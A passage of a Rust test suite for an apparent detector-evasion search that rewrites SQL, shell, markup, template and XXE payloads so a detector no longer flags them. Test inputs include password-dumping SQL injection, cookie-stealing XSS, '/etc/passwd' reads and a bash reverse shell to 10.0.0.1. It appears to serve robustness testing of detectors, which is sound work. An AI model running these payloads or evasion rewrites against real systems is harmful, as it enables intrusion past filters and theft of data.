    fn apply_all(rewrite: Rewrite, input: &[u8]) -> Vec<Vec<u8>> {
        let mut rng = Rng(1);
        let parameters = vec![b"a=1".to_vec(), b"b=2&c=3".to_vec()];
        let mut outputs: Vec<Vec<u8>> = (0..256)
            .filter_map(|_| {
                Candidate::new(input)
                    .rewrite(rewrite, &mut rng, &words(), &parameters)
                    .map(|candidate| candidate.bytes)
            })
            .collect();
        outputs.sort();
        outputs.dedup();
        outputs
    }

    fn text(bytes: Vec<u8>) -> String {
        String::from_utf8(bytes).expect("the rewrites keep UTF-8")
    }

    /// Asserts that no output of `rewrite` on `input` contains `bad`.
    #[track_caller]
    fn never(rewrite: Rewrite, input: &[u8], bad: &str) {
        for output in apply_all(rewrite, input) {
            let output = text(output);
            assert!(!output.contains(bad), "{rewrite}: {output}");
        }
    }

    #[test]
    fn names_round_trip_and_are_unique() {
        for &rewrite in Rewrite::ALL {
            assert_eq!(Rewrite::from_name(rewrite.name()), Some(rewrite));
            assert_eq!(rewrite.to_string(), rewrite.name());
        }
        let mut names: Vec<_> = Rewrite::ALL.iter().map(|rewrite| rewrite.name()).collect();
        names.sort_unstable();
        names.dedup();
        assert_eq!(names.len(), Rewrite::ALL.len());
        assert_eq!(Rewrite::from_name("nothing"), None);
    }

    #[test]
    fn the_kinds_of_rewrites_are_disjoint() {
        for category in Category::ALL {
            for rewrite in Rewrite::equivalences(category) {
                assert!(!Rewrite::dilutions(category).contains(rewrite));
                assert_ne!(*rewrite, Rewrite::Context);
            }
            assert!(!Rewrite::dilutions(category).contains(&Rewrite::Context));
        }
    }

    #[test]
    fn percent_escapes_are_read_as_their_bytes() {
        let read = units(b"a%27%2x%");
        let bytes: Vec<u8> = read.iter().map(|unit| unit.byte).collect();
        assert_eq!(bytes, b"a'%2x%");
        assert!(read[1].encoded && !read[2].encoded);
        assert_eq!(encode(b"a b/*", true), b"a%20b%2F%2A");
        assert_eq!(encode(b"a b", false), b"a b");
    }

    #[test]
    fn the_name_of_the_parameter_is_found() {
        assert_eq!(parameter_name(b"id=1 OR 1=1"), (Some(0), 3));
        assert_eq!(parameter_name(b"/products?id=10"), (Some(10), 13));
        assert_eq!(parameter_name(b"a=1&b=2"), (Some(0), 2));
        assert_eq!(parameter_name(b"1=1--"), (None, 0));
        assert_eq!(parameter_name(b"' OR '1'='1"), (None, 0));
        assert_eq!(parameter_name(b"../../etc/passwd"), (None, 0));
    }

    #[test]
    fn sql_is_read_with_its_strings_and_comments() {
        let read = |input: &[u8]| {
            let units = units(input);
            sql_states(&units)
        };
        let (states, end) = read(b"1' OR 'a b'='a");
        // The first quote closes the string that the payload starts in.
        assert_eq!(states[0], Sql::Quoted(b'\''));
        assert_eq!(states[1], Sql::Code);
        assert_eq!(states[8], Sql::Quoted(b'\''));
        assert_eq!(end, Sql::Quoted(b'\''));
        assert_eq!(read(b"1 UNION SELECT 1").1, Sql::Code);
        assert_eq!(read(b"admin'--").1, Sql::LineComment);
        assert_eq!(read(b"1' AND '#'='#").1, Sql::Quoted(b'\''));
        assert_eq!(read(b"1' AND 1=1#").1, Sql::LineComment);
        assert_eq!(read(b"1 /* a */ OR").1, Sql::Code);
        assert_eq!(read(b"x%27%20OR%201--").1, Sql::LineComment);
    }

    #[test]
    fn case_changes_touch_only_keywords_and_names() {
        let sql = b"1' UNION SELECT name FROM users--";
        let outputs = apply_all(Rewrite::SqlKeywordCase, sql);
        assert!(!outputs.is_empty());
        for output in outputs {
            assert!(output.eq_ignore_ascii_case(sql));
            let changed: Vec<usize> = (0..sql.len()).filter(|&at| output[at] != sql[at]).collect();
            assert_eq!(changed.len(), 1);
            assert_eq!(&output[16..20], b"name");
            assert_eq!(&output[26..31], b"users");
        }
        // Strings, comments, qualified names, and functions without `(`.
        for output in apply_all(Rewrite::SqlKeywordCase, b"1' OR 'select'='select") {
            assert!(output.ends_with(b"'select'='select"), "{}", text(output));
        }
        for output in apply_all(
            Rewrite::SqlKeywordCase,
            b"1 UNION SELECT user FROM t.user-- or",
        ) {
            let output = text(output);
            assert!(output.contains(" user "), "{output}");
            assert!(output.ends_with("t.user-- or"), "{output}");
        }
        // A function before its `(`.
        assert!(
            apply_all(Rewrite::SqlKeywordCase, b"1 AND user()")
                .iter()
                .any(|output| !output.starts_with(b"1 AND user"))
        );
        // Keywords in an encoded payload.
        assert!(!apply_all(Rewrite::SqlKeywordCase, b"1%27%20OR%201=1").is_empty());
        let markup = b"<img src='Pic.png' onerror=alert(1)>";
        for output in apply_all(Rewrite::MarkupCase, markup) {
            assert!(output.eq_ignore_ascii_case(markup));
            // Values keep their case.
            assert_eq!(&output[9..18], b"'Pic.png'");
            assert_eq!(&output[27..35], b"alert(1)");
        }
        // A `<` in a value opens no tag.
        never(Rewrite::MarkupCase, b"<a title=\"<b x\" href=y>", "<B");
        never(Rewrite::MarkupCase, b"<a title=\"<b x\" href=y>", "X");
    }

    #[test]
    fn sql_rewrites_leave_strings_and_comments_alone() {
        // `/**/` inside a string changes the string.
        never(Rewrite::SqlComment, b"admin'--", "/**/'");
        never(Rewrite::SqlComment, b"' OR '1'='1", "'/**/1");
        never(Rewrite::SqlComment, b"' OR '1'='1", "1/**/'");
        let outputs = apply_all(Rewrite::SqlComment, b"' OR '1'='1");
        assert!(outputs.contains(&b"'/**/OR '1'='1".to_vec()), "{outputs:?}");
        // The space that `--` needs in MySQL.
        never(Rewrite::SqlComment, b"1' OR 1=1-- -", "--/**/");
        never(Rewrite::SqlWhitespace, b"1' OR 1=1-- -", "--\n");
        never(Rewrite::SqlCommentText, b"1' OR 1=1-- -", "--/*");
        // MySQL reads `group_concat (` as a name, not a call.
        never(
            Rewrite::SqlComment,
            b"1 UNION SELECT group_concat(x)",
            "concat/**/(",
        );
        // A string and its prefix.
        never(Rewrite::SqlComment, b"1 UNION SELECT N'whoami'", "N/**/'");
        never(Rewrite::SqlComment, b"1 OR x'41'=1", "x/**/'");
        never(Rewrite::SqlComment, b"1 OR _utf8'a'=1", "8/**/'");
        never(Rewrite::SqlComment, b"1 OR E'a'=1", "E/**/'");
        // Spaces in strings.
        never(Rewrite::SqlWhitespace, b"1' OR 'a b'='a b", "a\tb");
        never(Rewrite::SqlCommentText, b"1' OR 'a b'='a b", "a/*");
    }

    #[test]
    fn spacing_rewrites_keep_what_their_interpreters_read() {
        let sql = b"1' OR 1=1--";
        for output in apply_all(Rewrite::SqlComment, sql) {
            let collapsed: String = text(output)
                .replace("/**/", " ")
                .split_whitespace()
                .collect();
            assert_eq!(collapsed, "1'OR1=1--");
        }
        for output in apply_all(Rewrite::SqlWhitespace, sql) {
            assert_eq!(output.len(), sql.len());
            assert!(
                output
                    .iter()
                    .zip(sql)
                    .all(|(&a, &b)| a == b || (b == b' ' && b"\t\n\r\x0c".contains(&a)))
            );
        }
        for output in apply_all(Rewrite::SqlWhitespace, b"1%20OR%201=1") {
            let mut decoded = text(output);
            assert!(!decoded.contains("%0b"), "{decoded}");
            for escape in ["%20", "%09", "%0a", "%0d", "%0c"] {
                decoded = decoded.replace(escape, " ");
            }
            assert_eq!(decoded, "1 OR 1=1");
        }
        let shell = b"; cat /etc/passwd";
        let outputs = apply_all(Rewrite::ShellQuote, shell);
        assert!(!outputs.is_empty());
        for output in outputs {
            let unquoted = text(output)
                .replace("''", "")
                .replace("\"\"", "")
                .replace('\\', "");
            assert_eq!(unquoted.as_bytes(), shell);
        }
        for output in apply_all(Rewrite::ShellQuote, b"a${IFS}b$IFS$9cat") {
            let output = text(output);
            assert!(
                output.contains("${IFS}") && output.contains("$IFS$9"),
                "{output}"
            );
        }
        for output in apply_all(Rewrite::ShellSeparator, shell) {
            let words: Vec<String> = text(output)
                .replace("${IFS}", " ")
                .replace("$IFS$9", " ")
                .split_whitespace()
                .map(str::to_owned)
                .collect();
            assert_eq!(words, [";", "cat", "/etc/passwd"]);
        }
        let path = b"../../etc/passwd";
        for output in apply_all(Rewrite::PathSegment, path) {
            let output = text(output);
            let normal: Vec<&str> = output
                .split('/')
                .filter(|part| !part.is_empty() && *part != ".")
                .collect();
            assert_eq!(normal, ["..", "..", "etc", "passwd"]);
        }
        let markup = b"x <img src=x onerror=alert(1)> y";
        let outputs = apply_all(Rewrite::MarkupSeparator, markup);
        assert!(!outputs.is_empty());
        for output in outputs {
            assert_eq!(output.len(), markup.len());
            // Only the spaces inside the tag change.
            assert_eq!(&output[..2], b"x ");
            assert_eq!(&output[output.len() - 2..], b" y");
            // The space after a value without quotes ends the value.
            assert!(contains(&output, b"x onerror"), "{}", text(output));
        }
        for template in [&b"{{7*7}}"[..], b"${7*7}", b"{%print 7%}", b"#{7*7}"] {
            let outputs = apply_all(Rewrite::TemplateSpace, template);
            assert!(!outputs.is_empty());
            for output in outputs {
                let output = text(output);
                assert!(
                    !output.contains("} }") && !output.contains("{ {") && !output.contains("% }"),
                    "{output}"
                );
                let collapsed: Vec<u8> = output.bytes().filter(|&byte| byte != b' ').collect();
                let original: Vec<u8> = template
                    .iter()
                    .copied()
                    .filter(|&byte| byte != b' ')
                    .collect();
                assert_eq!(collapsed, original);
            }
        }
        for output in apply_all(Rewrite::LineEnd, b"x\r\nSet-Cookie: a=b") {
            assert_eq!(output, b"x\nSet-Cookie: a=b");
        }
        for output in apply_all(Rewrite::LineEnd, b"x%0D%0aSet-Cookie:%20a=b") {
            assert_eq!(output, b"x%0aSet-Cookie:%20a=b");
        }
    }

    #[test]
    fn shell_rewrites_leave_quotes_redirections_and_comments_alone() {
        // A descriptor joined to the word before it is an argument.
        never(Rewrite::ShellSeparator, b"; id 2>&1", "IFS2");
        never(Rewrite::ShellSeparator, b"; id 2>&1", "$92");
        for output in apply_all(Rewrite::ShellSeparator, b"; id 2>&1") {
            assert!(
                output == b";\tid 2>&1" || output == b"; id\t2>&1" || contains(&output, b"IFS"),
                "{}",
                text(output)
            );
        }
        // Only a tab joins words that `${IFS}` would make into one that
        // means something else.
        for input in [
            &b"; if true; then id; fi"[..],
            b"; for x in a; do id; done",
            b"{ echo; }",
            b"[[ -f /x ]]",
            b"; X=1 echo",
            b"echo >/tmp/x -n",
            b"echo > /tmp/x -n",
            b"! id",
        ] {
            let outputs = apply_all(Rewrite::ShellSeparator, input);
            assert!(!outputs.is_empty(), "{}", text(input.to_vec()));
            for output in outputs {
                assert!(!contains(&output, b"IFS"), "{}", text(output));
            }
        }
        // `$` before `${IFS}` or `$IFS` would read another variable.
        never(Rewrite::ShellSeparator, b"echo $ x", "$$");
        never(Rewrite::ShellSeparator, b"echo $ x", "$${");
        for output in apply_all(Rewrite::ShellSeparator, b"echo $((1 + 2))") {
            // Only a tab goes inside arithmetic.
            let at = output
                .windows(3)
                .position(|window| window == b"$((")
                .expect("the expression is kept");
            assert!(!contains(&output[at..], b"IFS"), "{}", text(output));
        }
        for output in apply_all(
            Rewrite::ShellSeparator,
            b"bash -i >& /dev/tcp/10.0.0.1/8080 0>&1",
        ) {
            // Only a tab goes around a redirection and its target.
            let output = text(output);
            let at = output.find(">&").expect("the redirection is kept");
            assert!(!output[at - 1..].contains("IFS"), "{output}");
            assert!(
                output.ends_with("8080 0>&1") || output.ends_with("8080\t0>&1"),
                "{output}"
            );
        }
        // A `#` after `${IFS}` starts no comment.
        never(
            Rewrite::ShellSeparator,
            b"; cat /etc/passwd #note",
            "#note".replace('#', "IFS}#").as_str(),
        );
        never(Rewrite::ShellSeparator, b"; cat /etc/passwd #note", "$9#");
        never(Rewrite::ShellSeparator, b"; echo 'a b'", "a$");
        never(Rewrite::ShellSeparator, b"; echo 'a b'", "a\tb");
        // Quotes in quotes and in comments are literal.
        never(Rewrite::ShellQuote, b"; echo 'abc'", "a\"\"b");
        never(Rewrite::ShellQuote, b"; echo 'abc'", "a\\b");
        never(Rewrite::ShellQuote, b"; echo \"abc\"", "a''b");
        never(Rewrite::ShellQuote, b"; id #comment", "co''m");
        // Percent-escapes, assignments, and reserved words.
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%e\"");
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%e'");
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%e\\");
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%b\"");
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%b'");
        never(Rewrite::ShellQuote, b";%20id%ef%bc%9b", "%b\\");
        never(Rewrite::ShellQuote, b"; foo=bar id", "f''o");
        never(Rewrite::ShellQuote, b"; if true; then id; fi", "i''f");
        // Arithmetic and the user name of a tilde prefix.
        for output in apply_all(Rewrite::ShellQuote, b"echo $((ab+1)) ~root/x") {
            assert!(output.ends_with(b" $((ab+1)) ~root/x"), "{}", text(output));
        }
        // A comment after quotes that do not close would be quoted.
        assert!(apply_all(Rewrite::ShellCommentText, b"; echo 'abc").is_empty());
        for output in apply_all(Rewrite::ShellCommentText, b"; id") {
            assert!(output.starts_with(b"; id #"));
        }
        for output in apply_all(Rewrite::ShellCommentText, b";%20id") {
            assert!(output.starts_with(b";%20id%20%23"), "{}", text(output));
        }
    }

    #[test]
    fn template_rewrites_keep_delimiters_and_lookups() {
        never(Rewrite::TemplateSpace, b"${jndi:ldap://h.example/a}", " ");
        never(Rewrite::TemplateSpace, b"${${lower:j}ndi:x}", " ");
        never(Rewrite::TemplateSpace, b"${hostName}", " ");
        never(Rewrite::TemplateSpace, b"{{{x}}}", "{{ {");
        never(Rewrite::TemplateSpace, b"{{{x}}}", "} }");
        never(Rewrite::TemplateSpace, b"{%- if x -%}", "{% -");
        never(Rewrite::TemplateSpace, b"{%- if x -%}", "- %}");
        never(Rewrite::TemplateSpace, b"{{- x -}}", "- }}");
        assert!(!apply_all(Rewrite::TemplateSpace, b"${T(java.lang.Runtime)}").is_empty());
        // The sigils of Handlebars and Mustache, and the whitespace control
        // of Handlebars and Twig.
        for (input, split) in [
            (&b"{{#if x}}{{/if}}"[..], "{{ /"),
            (b"{{> partial}}", "{{ >"),
            (b"{{!c}}", "{{ !"),
            (b"{{^x}}", "{{ ^"),
            (b"{{&x}}", "{{ &"),
            (b"{{=<% %>=}}", "{{ ="),
            (b"{{~x~}}", "{{ ~"),
            (b"{{~x~}}", "~ }}"),
            (b"{%~ if x ~%}", "{% ~"),
            (b"{%~ if x ~%}", "~ %}"),
        ] {
            never(Rewrite::TemplateSpace, input, split);
        }
    }

    #[test]
    fn markup_rewrites_leave_raw_text_alone() {
        let script = b"<script>for(i=0;i<len;i++)alert(1)</script>";
        let outputs = apply_all(Rewrite::MarkupCase, script);
        assert!(!outputs.is_empty());
        for output in outputs {
            assert!(
                contains(&output, b">for(i=0;i<len;i++)alert(1)</"),
                "{}",
                text(output)
            );
        }
        never(Rewrite::MarkupSeparator, b"<style>a b</style>", "a\nb");
        never(Rewrite::MarkupSeparator, b"<style>a b</style>", "a/b");
        never(Rewrite::MarkupCase, b"<title>a <b c</title>", "<B");
        never(Rewrite::MarkupSeparator, b"<title>a <b c</title>", "b/c");
        // The end tag closes the raw text, whatever its case.
        assert!(
            apply_all(Rewrite::MarkupCase, b"<script>x</SCRIPT><img src=x>")
                .iter()
                .any(|output| !output.ends_with(b"<img src=x>"))
        );
    }

    #[test]
    fn markup_rewrites_keep_attributes() {
        never(Rewrite::MarkupSeparator, b"<a href =\"x\">", "href/");
        never(Rewrite::MarkupSeparator, b"<a href= \"x\">", "=/");
        never(
            Rewrite::MarkupSeparator,
            b"<img src=x onerror=alert(1)>",
            "x/",
        );
        let xml = b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>";
        assert!(apply_all(Rewrite::MarkupCase, xml).is_empty());
        let outputs = apply_all(Rewrite::MarkupSeparator, xml);
        assert!(!outputs.is_empty());
        for output in outputs {
            assert!(contains(&output, b"\"file:///etc/passwd\""));
            // No `/` separates the names of XML.
            let slashes = |bytes: &[u8]| bytes.iter().filter(|&&byte| byte == b'/').count();
            assert_eq!(slashes(&output), slashes(xml));
        }
    }

    #[test]
    fn dilutions_add_words_where_the_interpreter_ignores_them() {
        for output in apply_all(Rewrite::SqlCommentText, b"1 OR 1=1") {
            let output = text(output);
            assert!(!output.contains("bad */ word"), "{output}");
            let uncommented = output.replace("/*filler*/", " ").replace("/*<b>*/", " ");
            assert_eq!(uncommented, "1 OR 1=1");
        }
        for output in apply_all(Rewrite::SqlCommentText, b"admin'--") {
            assert!(output.starts_with(b"admin'-- "));
        }
        // A `#` in a string starts no comment.
        for output in apply_all(Rewrite::SqlCommentText, b"1' AND '#'='#") {
            assert!(!output.starts_with(b"1' AND '#'='# "), "{}", text(output));
        }
        // An encoded payload takes encoded words.
        let outputs = apply_all(Rewrite::SqlCommentText, b"q=1%27%20OR%201=1");
        assert!(!outputs.is_empty());
        for output in outputs {
            assert!(!output.contains(&b' '), "{}", text(output));
        }
        // An XML document takes no text before its prolog or after its root.
        assert!(apply_all(Rewrite::Text, b"<?xml version=\"1.0\"?><r>&e;</r>").is_empty());
        assert!(
            apply_all(
                Rewrite::Text,
                b"<!DOCTYPE r [<!ENTITY e SYSTEM \"x\">]><r>&e;</r>"
            )
            .is_empty()
        );
        // Words that would end a comment or that MySQL would run.
        let mut rng = Rng(4);
        let bad = [
            b"!50000 x".to_vec(),
            b"+ hint".to_vec(),
            b"ends/".to_vec(),
            b"a%0ab".to_vec(),
            b"a%0Db".to_vec(),
        ];
        for _ in 0..64 {
            assert_eq!(
                Rewrite::SqlCommentText.apply(b"1 OR 1=1", &mut rng, &bad[..3]),
                None
            );
            assert_eq!(
                Rewrite::SqlCommentText.apply(b"admin'--", &mut rng, &bad[3..]),
                None
            );
            assert_eq!(
                Rewrite::ShellCommentText.apply(b"; id", &mut rng, &bad[3..]),
                None
            );
        }
        for output in apply_all(Rewrite::Text, b"<svg onload=alert(1)>") {
            let output = text(output);
            // A word with markup is skipped.
            assert!(!output.contains("<b>"), "{output}");
            assert!(output.contains("<svg onload=alert(1)>"));
        }
        // A URL, script code, and a payload that ends in a tag or a script.
        assert!(apply_all(Rewrite::Text, b"javascript:alert(1)").is_empty());
        assert!(apply_all(Rewrite::Text, b" JavaScript:<b>x</b>").is_empty());
        assert!(apply_all(Rewrite::Text, b"';alert(1);//").is_empty());
        for input in [
            &b"<img src=x onerror=alert(1)"[..],
            b"<script>alert(1)",
            b"{{7*7",
        ] {
            for output in apply_all(Rewrite::Text, input) {
                assert!(output.ends_with(input), "{}", text(output));
            }
        }
    }

    #[test]
    fn the_name_of_the_parameter_is_kept_and_stays_one() {
        for &rewrite in Rewrite::ALL {
            for output in apply_all(rewrite, b"name=x' AND 1=1--") {
                assert!(
                    output.starts_with(b"name=") || output.starts_with(b"a=1&name="),
                    "{rewrite}"
                );
            }
        }
        for output in apply_all(Rewrite::Context, b"id=1") {
            assert!(output == b"a=1&id=1" || output == b"id=1&a=1");
        }
        for output in apply_all(Rewrite::Context, b"/products?id=1") {
            assert!(output == b"/products?a=1&id=1" || output == b"/products?id=1&a=1");
        }
        // An empty value stays before what is appended to it.
        let mut rng = Rng(2);
        let parameters = vec![b"a=1".to_vec()];
        let appended = (0..64)
            .filter_map(|_| {
                Candidate::new(b"id=").rewrite(Rewrite::Context, &mut rng, &words(), &parameters)
            })
            .find(|candidate| candidate.bytes == b"id=&a=1")
            .expect("a parameter is appended");
        assert_eq!(appended.value, 3..3);
        let commented = appended
            .rewrite(Rewrite::ShellCommentText, &mut rng, &words(), &parameters)
            .expect("a comment applies");
        assert!(commented.bytes.starts_with(b"id= #"));
        assert!(commented.bytes.ends_with(b"&a=1"));
        // A payload without a name stays a value.
        assert_eq!(
            apply_all(Rewrite::Context, b"' OR 1=1--"),
            [b"' OR 1=1--&a=1".to_vec()]
        );
        // The name stays protected after parameters go before it.
        let mut rng = Rng(5);
        let parameters = vec![b"page=2".to_vec()];
        let mut candidate = Candidate::new(b"order=1 AND sleep(5)");
        for _ in 0..200 {
            let rewrite = [
                Rewrite::Context,
                Rewrite::SqlKeywordCase,
                Rewrite::SqlComment,
                Rewrite::ShellQuote,
                Rewrite::SqlCommentText,
                Rewrite::Text,
            ][rng.below(6)];
            if let Some(next) = candidate.rewrite(rewrite, &mut rng, &words(), &parameters)
                && next.bytes.len() < 400
            {
                candidate = next;
            }
            let name = candidate.value.start - b"order=".len();
            assert_eq!(&candidate.bytes[name..candidate.value.start], b"order=");
        }
        assert!(candidate.bytes.starts_with(b"page=2&"));
    }

    #[test]
    fn rewrites_take_linear_time() {
        // Payloads on which rewrites once took quadratic time: a long tag,
        // whose every position read the tag before it, and a long word
        // before many spaces, each of which read the words around it.
        let shapes: [fn(usize) -> Vec<u8>; 3] = [
            |len| {
                let mut payload = b"<img src=x onerror=alert(1) ".to_vec();
                payload.extend(b"ab ".iter().cycle().take(len));
                payload
            },
            |len| [&b"; "[..], &vec![b'a'; len / 2], &vec![b' '; len / 2], b"b"].concat(),
            |len| [&b"1' OR "[..], &b"a ".repeat(len / 2), b"--"].concat(),
        ];
        // The fastest of three runs of every rewrite.
        let time = |payload: &[u8]| {
            (0..3)
                .map(|_| {
                    let start = std::time::Instant::now();
                    let mut rng = Rng(9);
                    for &rewrite in Rewrite::ALL {
                        let _ = Candidate::new(payload).rewrite(rewrite, &mut rng, &words(), &[]);
                    }
                    start.elapsed()
                })
                .min()
                .expect("three runs")
        };
        for shape in shapes {
            let (small, large) = (time(&shape(2048)), time(&shape(32768)));
            // Linear work takes about 16 times as long, quadratic 256.
            assert!(
                large < small * 64 + std::time::Duration::from_millis(5),
                "{small:?} for 2 KiB, {large:?} for 32 KiB"
            );
        }
    }

    #[test]
    fn rewrites_that_apply_nowhere_return_none() {
        let mut rng = Rng(3);
        for &rewrite in Rewrite::ALL {
            assert_eq!(
                Candidate::new(b"").rewrite(rewrite, &mut rng, &[], &[]),
                None,
                "{rewrite}"
            );
        }
    }

    #[test]
    fn default_rewrites_are_those_of_the_categories() {
        assert_eq!(
            default_rewrites(CategorySet::from(Category::SqlInjection)),
            Rewrite::equivalences(Category::SqlInjection)
        );
        assert!(default_rewrites(CategorySet::from(Category::Malformed)).is_empty());
        let detector = Detector::new();
        // The input is flagged as a command, and may be as a path too: the
        // search takes only the rewrites of the flagged categories.
        let outcome = Search::new(&detector).run(b"; cat /etc/passwd");
        assert!(outcome.categories().contains(Category::CommandInjection));
        assert!(
            outcome.rewrites().iter().all(|rewrite| outcome
                .categories()
                .iter()
                .any(|category| Rewrite::equivalences(category).contains(rewrite))),
            "{outcome:?}"
        );
    }

    #[test]
    fn a_search_never_raises_the_margin_and_is_deterministic() {
        let detector = Detector::new();
        for evade_all in [false, true] {
            let search = Search::new(&detector)
                .rewrites(Rewrite::ALL)
                .evade_all(evade_all)
                .budget(300)
                .seed(7);
            for payload in [
                &b"1' UNION SELECT username, password FROM users--"[..],
                b"<script>alert(document.cookie)</script>",
                b"; cat /etc/passwd",
                b"{{7*7}}",
            ] {
                let outcome = search.run(payload);
                let objective = if evade_all {
                    CategorySet::ALL
                } else {
                    outcome.categories()
                };
                assert!(outcome.margin() <= outcome.initial_margin());
                assert!(outcome.evaluations() <= 300);
                assert!(outcome.input().len() <= payload.len() + 512);
                assert_eq!(outcome, search.run(payload));
                assert_eq!(outcome.detection(), detector.detect(outcome.input()));
                assert_eq!(outcome.margin(), search.margin(outcome.input(), objective));
                // The margin is at least 0 exactly when a category is
                // flagged.
                assert_eq!(
                    outcome.margin() >= 0,
                    !outcome
                        .detection()
                        .flagged()
                        .intersection(objective)
                        .is_empty()
                );
                assert_eq!(
                    outcome.evaded(),
                    outcome
                        .detection()
                        .flagged()
                        .intersection(outcome.categories())
                        .is_empty()
                );
                assert_eq!(outcome.unflagged(), !outcome.detection().is_flagged());
                if evade_all && outcome.unflagged() {
                    assert!(outcome.evaded());
                }
            }
        }
    }

    #[test]
    fn the_margin_orders_like_the_scores() {
        let detector = Detector::new();
        let search = Search::new(&detector);
        let sql = CategorySet::from(Category::SqlInjection);
        assert!(search.margin(b"1' UNION SELECT username, password FROM users--", sql) >= 0);
        assert!(search.margin(b"the quick brown fox", sql) < 0);
        assert!(search.margin(b"x", sql) < 0);
        assert_eq!(search.margin(b"x", CategorySet::EMPTY), i64::MIN);
    }

    #[test]
    fn the_margin_is_measured_from_each_threshold() {
        let payload = b"' UNION SELECT '<script>alert(1)</script>'--";
        let both = CategorySet::from(Category::SqlInjection).with(Category::MarkupInjection);
        for (sql, markup) in [(128, 128), (200, 128), (128, 220), (0, 255), (255, 0)] {
            let detector = Detector::from_parts(
                Scorer::new(),
                Thresholds::uniform(Threshold::at(128))
                    .with(Category::SqlInjection, Threshold::at(sql))
                    .with(Category::MarkupInjection, Threshold::at(markup)),
            );
            let search = Search::new(&detector);
            for input in [&payload[..], b"x", b"hello world", b"<b>hi</b>"] {
                let flagged = detector.detect(input).flagged();
                for categories in [
                    both,
                    CategorySet::from(Category::SqlInjection),
                    CategorySet::ALL,
                ] {
                    assert_eq!(
                        search.margin(input, categories) >= 0,
                        !flagged.intersection(categories).is_empty(),
                        "{sql} {markup} {categories:?}"
                    );
                }
            }
        }
        // A category that is never flagged does not count.
        let detector = Detector::from_parts(
            Scorer::new(),
            Thresholds::uniform(Threshold::at(128)).with(Category::SqlInjection, Threshold::NEVER),
        );
        let search = Search::new(&detector).rewrites(Rewrite::ALL);
        assert_eq!(
            search.margin(payload, both),
            search.margin(payload, CategorySet::from(Category::MarkupInjection))
        );
        assert_eq!(
            search.margin(payload, CategorySet::from(Category::SqlInjection)),
            i64::MIN
        );
    }

    #[test]
    fn fields_are_scored_apart() {
        let detector = Detector::new();
        let search = Search::new(&detector).fields(Some(b'&'));
        let input = b"page=2&q=<script>alert(1)</script>&lang=en";
        let markup = CategorySet::from(Category::MarkupInjection);
        let fields = input.split(|&byte| byte == b'&');
        assert_eq!(
            search.run(input).initial(),
            detector.detect_fields(fields.clone())
        );
        assert_eq!(
            search.margin(input, markup),
            fields
                .map(|field| Search::new(&detector).margin(field, markup))
                .max()
                .unwrap()
        );
        // Parameters around a payload are fields of their own.
        let payload = b"<script>alert(1)</script>";
        let outcome = search
            .rewrites(&[Rewrite::Context])
            .budget(200)
            .run(payload);
        assert!(!outcome.evaded());
        assert_eq!(outcome.margin(), outcome.initial_margin());
    }

    #[test]
    fn an_input_that_is_not_flagged_needs_no_search() {
        let detector = Detector::new();
        for evade_all in [false, true] {
            let outcome = Search::new(&detector)
                .evade_all(evade_all)
                .run(b"hello world");
            assert!(!outcome.evaded());
            assert!(outcome.unflagged());
            assert_eq!(outcome.evaluations(), 0);
            assert_eq!(outcome.input(), b"hello world");
            assert!(outcome.categories().is_empty());
            assert!(outcome.rewrites().is_empty());
        }
    }

    #[test]
    fn a_search_ends_when_the_categories_are_no_longer_flagged() {
        // A threshold at the score of the input flags only scores at least
        // as high, which a few rewrites leave.
        let input = b"1' OR '1'='1";
        let initial = Scorer::new().score(input).get(Category::SqlInjection);
        assert!(initial > 192);
        let detector =
            Detector::from_parts(Scorer::new(), Thresholds::uniform(Threshold::at(initial)));
        let outcome = Search::new(&detector)
            .categories(Category::SqlInjection)
            .rewrites(&[Rewrite::Context, Rewrite::SqlWhitespace])
            .run(input);
        assert!(outcome.evaded());
        assert!(outcome.scores().get(Category::SqlInjection) < initial);
        assert!(!outcome.rewrites().is_empty());
        assert_ne!(outcome.input(), input);
    }

    #[test]
    fn debug_output_shows_no_input_bytes() {
        let detector = Detector::new();
        let outcome = Search::new(&detector)
            .rewrites(&[Rewrite::MarkupCase])
            .budget(10)
            .run(b"<script>secret</script>");
        let text = format!("{outcome:?}");
        assert!(!text.contains("secret"));
        assert!(text.contains("len"));
        assert!(text.contains("rewrites"));
    }

    #[test]
    fn search_debug_shows_configuration_without_caller_bytes() {
        let detector = Detector::new();
        let mut word = b"private-word-7c2f".to_vec();
        word.resize(101, b'w');
        word.extend_from_slice(&[0, 255]);
        let mut parameter = b"token=private-parameter-54b1".to_vec();
        parameter.resize(109, b'p');
        parameter.extend_from_slice(&[0, 255]);
        let word = word.as_slice();
        let parameter = parameter.as_slice();
        let seed = 0x1234_5678_9abc_def0;
        let search = Search::new(&detector)
            .categories(Category::SqlInjection)
            .evade_all(true)
            .fields(Some(b'~'))
            .rewrites(&[Rewrite::Context])
            .words([word])
            .parameters([parameter])
            .budget(17)
            .candidates(3)
            .patience(4)
            .growth(23)
            .seed(seed);

        for output in [format!("{search:?}"), format!("{search:#?}")] {
            let compact: String = output
                .chars()
                .filter(|c| !c.is_ascii_whitespace())
                .collect();
            for bytes in [word, parameter] {
                for rendered in [format!("{bytes:?}"), format!("{bytes:#?}")] {
                    let rendered: String = rendered
                        .chars()
                        .filter(|c| !c.is_ascii_whitespace())
                        .collect();
                    assert!(!compact.contains(&rendered));
                }
            }
            assert!(output.contains("word_count"));
            assert!(output.contains("parameter_count"));
            assert!(output.contains("budget"));
            assert!(output.contains("Context"));
            assert!(!output.contains("detector"));
            assert!(!output.contains("seed"));
            assert!(!output.contains('~'));
            assert!(!output.contains("126"));
            assert!(!output.contains(&seed.to_string()));
            assert!(!output.contains(&format!("{seed:#x}")));
            assert!(!output.contains(&format!("{seed:x}")));
            assert!(!output.contains(&word.len().to_string()));
            assert!(!output.contains(&parameter.len().to_string()));
            assert!(!output.contains("private"));
        }
    }

    #[test]
    fn internal_debug_omits_candidate_bytes_and_sql_quote() {
        let input: &[u8] = b"id=private-candidate-7c2f\x00\xff";
        let candidate = Candidate::new(input);
        for output in [format!("{candidate:?}"), format!("{candidate:#?}")] {
            let compact: String = output
                .chars()
                .filter(|c| !c.is_ascii_whitespace())
                .collect();
            for rendered in [format!("{input:?}"), format!("{input:#?}")] {
                let rendered: String = rendered
                    .chars()
                    .filter(|c| !c.is_ascii_whitespace())
